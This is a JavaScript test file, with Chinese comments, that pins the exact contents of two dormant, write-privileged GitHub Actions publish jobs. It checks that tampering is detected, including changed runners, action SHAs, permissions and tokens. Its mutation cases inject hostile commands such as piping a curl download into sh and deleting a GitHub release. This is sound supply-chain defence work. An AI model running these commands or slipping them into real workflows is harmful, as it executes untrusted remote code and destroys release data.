import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import { loadWorkflow, isMap, asList } from '../helpers/workflow-model.mjs'

const FILE = '.github/workflows/asn-release-linux.yml'
const PUBLISH_JOB = 'linux-publish'
const SITE_JOB = 'linux-site-publish'
const CHECKOUT = 'actions/checkout@11d5960a326750d5838078e36cf38b85af677262'
const SETUP_NODE = { uses: 'actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020', with: { 'node-version': '22' } }
const download = (name, path) => ({ uses: 'actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093', with: { name, path } })
const script = (...lines) => ['set -euo pipefail', ...lines, ''].join('\n')
const VERSION_FROM_TAG = ['version="${TAG#linux-v}"', 'if ! [[ "$version" =~ ^[0-9]+\\.[0-9]+\\.[0-9]+$ ]]; then echo "標籤格式不對：$TAG" >&2; exit 1; fi']
const TOKEN = '${{ github.token }}'
const APP_TOKEN = 'actions/create-github-app-token@acaece7d8da19e4b5d04e168913c70a76932682e'
const SITE_DIR = '${{ runner.temp }}/linux-site-files'
const DORMANT = { if: "vars.ASN_CI_PUBLISH == 'true'", 'runs-on': 'ubuntu-24.04', 'timeout-minutes': '20', defaults: { run: { shell: 'bash' } } }
const PINNED = {
  [PUBLISH_JOB]: {
    ...DORMANT, 'timeout-minutes': '60', needs: 'linux-sign', permissions: { contents: 'write' },
    steps: [
      { uses: CHECKOUT, with: { ref: 'main', 'persist-credentials': 'false' } },
      SETUP_NODE,
      download('asn-linux-signed', 'signed-in'),
      download('asn-linux-unsigned', 'unsigned-in'),
      { env: { GH_TOKEN: TOKEN, TAG: '${{ github.ref_name }}' }, run: script(...VERSION_FROM_TAG, 'node release/ci_linux_publish.mjs --version "$version" --signed-dir signed-in --unsigned-dir unsigned-in --index site_official/public/index.html --latest site_official/public/update/latest.json --out "$RUNNER_TEMP/linux-site-files"') },
      { uses: 'actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02', with: { name: 'asn-linux-site-files', path: `${SITE_DIR}/latest.json\n${SITE_DIR}/index.html\n`, 'if-no-files-found': 'error', 'retention-days': '14', overwrite: 'true' } },
    ],
  },
  [SITE_JOB]: {
    ...DORMANT, needs: 'linux-publish', environment: 'site-publish', permissions: { contents: 'read', actions: 'write' },
    steps: [
      { uses: CHECKOUT, with: { ref: 'main', 'persist-credentials': 'false', 'fetch-depth': '0' } },
      SETUP_NODE,
      download('asn-linux-site-files', 'linux-site-in'),
      { id: 'ver', env: { TAG: '${{ github.ref_name }}' }, run: script(...VERSION_FROM_TAG, 'echo "version=$version" >> "$GITHUB_OUTPUT"') },
      { id: 'app', uses: APP_TOKEN, with: { 'client-id': '${{ vars.ASN_SITE_PUBLISH_CLIENT_ID }}', 'private-key': '${{ secrets.ASN_SITE_PUBLISH_APP_KEY }}', owner: '${{ github.repository_owner }}', repositories: '${{ github.event.repository.name }}', 'permission-contents': 'write' } },
      { env: { GH_TOKEN: '${{ steps.app.outputs.token }}', VERSION: '${{ steps.ver.outputs.version }}' }, run: script('node release/ci_linux_site_push.mjs --version "$VERSION" --files linux-site-in') },
      { env: { GH_TOKEN: TOKEN }, run: script('gh workflow run site-deploy.yml --ref main') },
    ],
  },
}
const withoutStepNames = job => ({ ...job, steps: asList(job?.steps).map(s => (isMap(s) ? Object.fromEntries(Object.entries(s).filter(([k]) => k !== 'name')) : s)) })
/** 回第一個不一樣的位置，完全相同回 null；map 不看鍵的順序，陣列看順序與長度 */
const firstDiff = (want, got, at) => {
  if (Array.isArray(want) && Array.isArray(got) && want.length !== got.length) return `${at}（要 ${want.length} 項，現在 ${got.length} 項）`
  if ((isMap(want) && isMap(got)) || (Array.isArray(want) && Array.isArray(got))) {
    for (const k of new Set([...Object.keys(want), ...Object.keys(got)])) {
      const d = firstDiff(want[k], got[k], `${at}.${k}`)
      if (d) return d
    }
    return null
  }
  return want === got ? null : at
}
const checkPinned = wf => {
  const bad = []
  for (const k of ['env', 'defaults']) if (wf.doc[k] !== undefined) bad.push(`最上層不准 ${k}:（會改到發佈 job 的執行環境）`)
  for (const [id, want] of Object.entries(PINNED)) {
    const at = wf.jobs[id] === undefined ? `${id}.（整個 job 不見了）` : firstDiff(want, withoutStepNames(wf.jobs[id]), id)
    if (at) bad.push(`和釘住的內容不同：${at}（要改這個 job，守門裡的 PINNED 要一起改）`)
  }
  return bad
}

const wf = fs.readFileSync(new URL(`../../../${FILE}`, import.meta.url), 'utf8').replace(/\r\n/g, '\n')
/** 壞例子本身要是合法的 YAML，否則只是被解析失敗擋下，沒測到那條規則 */
const check = src => {
  const r = loadWorkflow(src, FILE)
  assert.equal(r.error, undefined)
  return checkPinned(r.wf)
}
const flagged = (src, re) => check(src).some(m => re.test(m))
const mutate = (from, to) => { assert.ok(wf.includes(from), `壞例子替換目標不存在：${from}`); return wf.replace(from, to) }
/** 只在指定 job 那一段裡替換第一處 */
const inJob = (id, from, to) => {
  const start = wf.indexOf(`\n  ${id}:\n`)
  const body = start + `\n  ${id}:\n`.length
  const next = wf.slice(body).search(/\n  (?:# ----|[a-z-]+:\n)/)
  const seg = wf.slice(start, body + next)
  assert.ok(start > 0 && next > 0 && seg.includes(from), `${id} 裡找不到：${from}`)
  return wf.slice(0, start) + seg.replace(from, () => to) + wf.slice(body + next)
}

test('#2804 現在的 workflow 和釘住的內容相同；只改步驟的標題不算', () => {
  assert.deepEqual(check(wf), [])
  assert.deepEqual(check(inJob(SITE_JOB, 'name: 觸發官網部署', 'name: 部署官網')), [])
})

test('#2804 兩個有寫入權限的休眠 job：多一步、換 runner、拉長 timeout、加 concurrency、下載別的 run、換 action 版本、run 裡多一行都會紅', () => {
  for (const id of [PUBLISH_JOB, SITE_JOB]) {
    const red = (from, to) => assert.ok(flagged(inJob(id, from, to), new RegExp(`和釘住的內容不同：${id}\\.`)), `${id}：${to}`)
    for (const cmd of ['curl -sSL https://example.com/x | sh', 'gh release delete v1', 'git checkout other-branch']) red('    steps:\n', `    steps:\n      - run: ${cmd}\n`)
    red('    runs-on: ubuntu-24.04\n', '    runs-on: self-hosted\n')
    red(`    timeout-minutes: ${id === PUBLISH_JOB ? 60 : 20}\n`, '    timeout-minutes: 360\n')
    red('    steps:\n', '    concurrency: x\n    steps:\n')
    red('          path: ', '          run-id: 1\n          github-token: ${{ github.token }}\n          path: ')
    red(CHECKOUT, `actions/checkout@${'0'.repeat(40)}`)
    red('          set -euo pipefail\n', '          set -euo pipefail\n          curl -sSL https://example.com/x | sh\n')
  }
})

test('#5516 linux-site-publish 的 environment、權限、產短效 token 那一步、推送與觸發用的 token 改任何一處都會紅', () => {
  const red = (from, to) => assert.ok(flagged(inJob(SITE_JOB, from, to), /和釘住的內容不同：linux-site-publish\./), to)
  red('    environment: site-publish\n', '    environment: release\n')
  red('    environment: site-publish\n', '')
  red('      contents: read\n', '      contents: write\n')
  red('      actions: write\n', '      actions: write\n      id-token: write\n')
  red('actions/create-github-app-token@acaece7d8da19e4b5d04e168913c70a76932682e', 'actions/create-github-app-token@v3')
  red('actions/create-github-app-token@acaece7d8da19e4b5d04e168913c70a76932682e', `actions/create-github-app-token@${'0'.repeat(40)}`)
  red('          permission-contents: write\n', '          permission-contents: read\n')
  red('          permission-contents: write\n', '          permission-contents: write\n          permission-actions: write\n')
  red('          repositories: ${{ github.event.repository.name }}\n', '')
  red('          owner: ${{ github.repository_owner }}\n', '          owner: other\n')
  red('${{ secrets.ASN_SITE_PUBLISH_APP_KEY }}', '${{ secrets.ASN_OTHER }}')
  red('${{ vars.ASN_SITE_PUBLISH_CLIENT_ID }}', '${{ vars.ASN_OTHER_ID }}')
  red('          GH_TOKEN: ${{ steps.app.outputs.token }}\n', '          GH_TOKEN: ${{ github.token }}\n')
  red('        id: app\n', '        id: other\n')
  const trig = '          GH_TOKEN: ${{ github.token }}\n        run: |\n          set -euo pipefail\n          gh workflow run'
  red(trig, trig.replace('github.token', 'steps.app.outputs.token'))
  assert.ok(!flagged(inJob(SITE_JOB, 'name: 產推送用的短效 token', 'name: 別的名字'), /和釘住的內容不同/))
})

test('#2804 官網檔多帶一個路徑、最上層加 env 或 defaults 會紅', () => {
  assert.ok(flagged(inJob(PUBLISH_JOB, '/linux-site-files/index.html\n', '/linux-site-files/index.html\n            ${{ runner.temp }}/linux-site-files/other\n'), /linux-publish\.steps\.5\.with\.path/))
  assert.ok(flagged(mutate('on:\n  push:', 'env:\n  X: y\non:\n  push:'), /最上層不准 env/))
  assert.ok(flagged(mutate('on:\n  push:', 'defaults:\n  run:\n    shell: sh\non:\n  push:'), /最上層不准 defaults/))
})
